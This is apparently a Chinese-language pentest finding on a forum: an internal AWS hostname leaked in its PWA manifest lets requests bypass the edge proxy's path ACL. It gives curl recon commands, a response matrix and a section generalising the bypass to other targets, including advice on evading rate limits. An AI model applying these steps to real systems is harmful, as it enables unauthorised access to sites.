# Invision(IPS) 内部 EKS 入口公网 443 直连：绕过 openresty 边缘路径级 ACL

> vuln_class（发现侧）：auth-validate control ｜ KB 归类：waf（边缘访问控制绕过 / 源站直连）
> 已合并两轮独立验证（finding 4000 / finding 4027，同一入口），补齐 REST 面、PHP 层与静态组件层的判据。

## 1. 一句话

论坛站 PWA manifest（`/manifest.webmanifest`）的 `scope` 字段明文写着内部主机名 `invision.prod.aws.1winforum.com`（AWS EKS + istio-envoy）。该主机公网 443 可直接建连，且**未纳入边缘 openresty（Oneresty）的路径级 ACL**：
同一路径 `/store/` 在边缘域回 `403`（openresty 统一拦截页），在内部入口回 `200 / ~48KB` 正常渲染的 IPS 页面；`/api/core/*` 直接回 IPS REST 的 JSON 错误信封。结论：边缘层的路径/目录级访问控制被整体绕开，可到达 IPS 应用层、REST API 面与 PHP 层。

## 2. 前置条件

- 论坛域公网可达；本机可出站 443
- 零账号 / 零 Cookie / 零 Authorization
- `curl` 必须 `-sk --noproxy '*'`（走平台 mitm 代理会改写响应、甚至把请求送回边缘，制造"直连成功"的假象）
- 必须用 `--resolve <host>:443:<ip>` 同时固定 **Host 与 SNI**（istio-envoy 按 Host 路由；只改 Host 头不改 SNI 会落到默认 vhost）
- 串行 ≤1 req/s（该入口 `/api` 有 bad-key 限速），全部只读 GET

## 3. 六步复现（每步带判据）

### S1 内部主机名的来源（不是猜的）

```bash
curl -sk --noproxy '*' --resolve forum.<domain>:443:<edge_ip> \
  https://forum.<domain>/manifest.webmanifest
```

期望 `200`：

```json
{"scope":"https://invision.prod.aws.<brand>.com/","cache_key":1692875360}
```

判据：`scope` 字段明文写出内部主机名 —— 这是站点自身泄露，不是字典猜的。

### S2 解析与直连可达

```bash
getent ahosts invision.prod.aws.<brand>.com      # → 两个源站 IP
curl -sk --noproxy '*' --resolve invision.prod.aws.<brand>.com:443:<ip1> \
  -D - -o /dev/null https://invision.prod.aws.<brand>.com/
```

期望：`HTTP/2 200`、`server: istio-envoy`、`set-cookie: ips4_IPSSessionFront=...`、`x-ips-loggedin: 0`。
判据：`server: istio-envoy` 与边缘域的 openresty 完全是两套栈 ⇒ 请求已绕过前置边缘代理。

### S3 决定性差分：同一路径、两台主机

```bash
# 边缘域（基线，被路径级 deny）
curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  --resolve forum.<domain>:443:<edge_ip> https://forum.<domain>/store/
# → 403，正文含 <title>403 Forbidden</title> ... <hr><center>openresty</center>

# 内部入口（同一路径直出业务）
curl -sk --noproxy '*' -o store.html -w '%{http_code} %{size_download}\n' \
  --resolve invision.prod.aws.<brand>.com:443:<ip1> \
  https://invision.prod.aws.<brand>.com/store/
# → 200 ~48KB，正文含 data-pageapp="nexus" / IPS 原生盒子
```

判据三要素：状态码 + 字节数 + `server` 头。**不要只认字节数**：实测同一产品线拦截页出现过 `150B` 与 `552B` 两种版本（版本/节点漂移），稳定判据是正文里的 `<hr><center>openresty</center>` 与 `server` 响应头。

### S4 路径矩阵：被边缘挡住的面在内部入口全部打开

| 路径 | 边缘域 | 内部入口 |
|---|---|---|
| `/store/` | 403 openresty | 200 ~48KB `data-pageapp="nexus"` |
| `/forums/` | 403 | 200 ~162KB `data-pageapp="forums"` |
| `/login/` | 403 | 200 ~42KB `data-pageapp="core"` |
| `/register/` | 403 | 200 ~49KB（含 recaptcha 与注册表单） |
| `/search/` | 403 | 200 ~98KB `data-pageapp="core"` |
| `/lostpassword/` | 403 | 200 ~42KB `data-pageapp="core"` |
| `/conf_global.php` | 403 | 200（`text/html`，**body 0 字节** ⇒ PHP 已执行，未泄露源码） |
| `/applications/` `/interface/` `/uploads/` | 403 | 可达 |
| `/api/core/hello` | 403（被边缘吞掉） | 401 IPS JSON 信封 |
| `/admin/` | 403 openresty | `404 / 555B` nginx 默认页（ingress 独立规则切断，非 IPS ACP） |

### S5 IPS REST 面外露（不是数据，但是通道）

```bash
curl -sk --noproxy '*' --resolve invision.prod.aws.<brand>.com:443:<ip1> \
  https://invision.prod.aws.<brand>.com/api/core/hello
```

| 请求 | 响应 |
|---|---|
| 无凭据 | `401 / 65B` `{"errorCode":"2S290/6","errorMessage":"NO_API_KEY"}` |
| `Authorization: Bearer <随机 32hex>` | `401 / 75B` `{"errorCode":"3S290/9","errorMessage":"INVALID_ACCESS_TOKEN"}` |
| `Authorization: Basic <base64>` 或 `?key=<随机>` | `429 / 85B` `{"errorCode":"1S290/D","errorMessage":"TOO_MANY_REQUESTS_WITH_BAD_KEY"}` |

判据：返回的是**应用层 REST 的 JSON 信封**，不是边缘拦截 HTML ⇒ 路由真实存在。`/api/core/members`、`/api/forums/topics`、`/api/core/system` 同门同响应。
注意：bad-key 限速窗口 >30s 未衰减，探测必须节流，否则全线 429。

### S6 PHP 层与静态组件的指纹

```bash
curl -sk --noproxy '*' --resolve ... https://invision.prod.aws.<brand>.com/zzz-nonexist-9911.php
# → 404 / 16B  "File not found."   （PHP-FPM 指纹，边缘域为 403 openresty）

curl -sk --noproxy '*' --resolve ... \
  https://invision.prod.aws.<brand>.com/applications/core/interface/ckeditor/ckeditor/CHANGES.md
# → 200 / ~310KB text/markdown，首行 "CKEditor 4 Changelog" / "Version 4.24.0"
```

判据：CKEditor 4.x 仍随包分发 ⇒ 该实例为 IPS 4.x 分支；`File not found.` 是 PHP-FPM 的固定 404 文案，可用来区分「nginx 切断」与「PHP 处理」。

## 4. 判据汇总（缺一不可）

1. `/manifest.webmanifest` 的 `scope` 出现内部主机名（来源是站点自身）；
2. 该主机名解析出公网 IP，443 建连成功且 `server: istio-envoy`；
3. 同一路径在两台主机上码/字节显著不同，且内部侧回的是应用层报文（IPS HTML / REST JSON / PHP 文案）；
4. 两台源站 IP 结果一致（排除单节点差异）。

## 5. 影响（不夸大）

- ✅ 已证实：内部主机名泄露 + 公网 443 直连 + 边缘路径级 ACL 整体失效（`/store/ /forums/ /login/ /register/ /search/ /lostpassword/ /applications/ /interface/ /uploads/ /api/ /conf_global.php` 全部到达应用层），IPS REST 面与 PHP 层可见。
- ⚠️ 未证明：未取得任何业务数据或权限 —— store 分类为空、`/admin/` 被 ingress nginx 404 切断、REST 无 key 恒 401/429、`conf_global.php` 空体、sitemap 仅公开内容。IPS 自身 ACL 仍生效。
- 分级：**medium**（边缘访问控制整体失效 + 应用层/REST 面外露，纵深防御缺失 + 内部资产名泄露），**不按数据泄露定级**。
- 情报价值：这是一条「无边缘防护通道」，后续测 IPS REST 无 key 端点、成员 profile 面、IPS 4.x 其它 CVE 都应从这里打。

## 6. 失败 / 误判常见原因

| 现象 | 原因 / 处理 |
|---|---|
| 000 / 证书错误 / 落到别的站 | 只改了 Host 头没改 SNI → 必须 `--resolve` 同时钉住两者 |
| 全部 403 且字节数固定 | 命中了边缘域而非内部入口；用 `-w '%{remote_ip}'` 自检是否等于目标 IP |
| 出现 `200 Connection Established` / remote_ip=127.0.0.1 | 走了代理；`--noproxy '*'` |
| 403 字节数与旧记录不符（150 vs 552） | 拦截页会随版本/节点变化 → 改判正文特征（`<hr><center>openresty</center>`）与 `server` 头 |
| `/admin/` 403 就断言 ACP 不可达 | 内部入口的 `/admin/` 是 ingress nginx 404，说明 ingress 有独立规则；IPS ACP 真实路径可能已在 config 中改名，值得单独枚举 |
| `/api/*` 全线 429 | bad-key 限速已触发，窗口 >30s；降频或换 IP 段 |
| 带 Cookie 测试后行为变化 | `ips4_IPSSessionFront` 会引入登录分支干扰 → 保持完全匿名最易复现 |

## 7. 证伪条件

若该内部入口的 `/store/` 也返回 openresty 拦截页，或该主机 443 不再可达，则本结论不成立。

## 8. 通用化（换目标怎么套）

1. 抓论坛类 / PWA 站点（Invision、Discourse、XenForo 等）的 `/manifest.webmanifest`、`/manifest.json`，grep `scope` / `start_url` / `id`；
2. 同思路再扫 `robots.txt`、`sitemap.xml`、前端 JS 的 `apiBaseUrl`/`baseURL`、RSS、邮件头，捞内部主机名；
3. 对捞到的主机名 `getent ahosts` / `dig`，解析出公网 IP 即试 443/80 直连；
4. 做「边缘域 vs 内部入口」同路径差分矩阵（状态码 + 字节数 + `server` 头三要素），确认边缘策略被绕开后再往 REST / 后台 / 上传目录推进。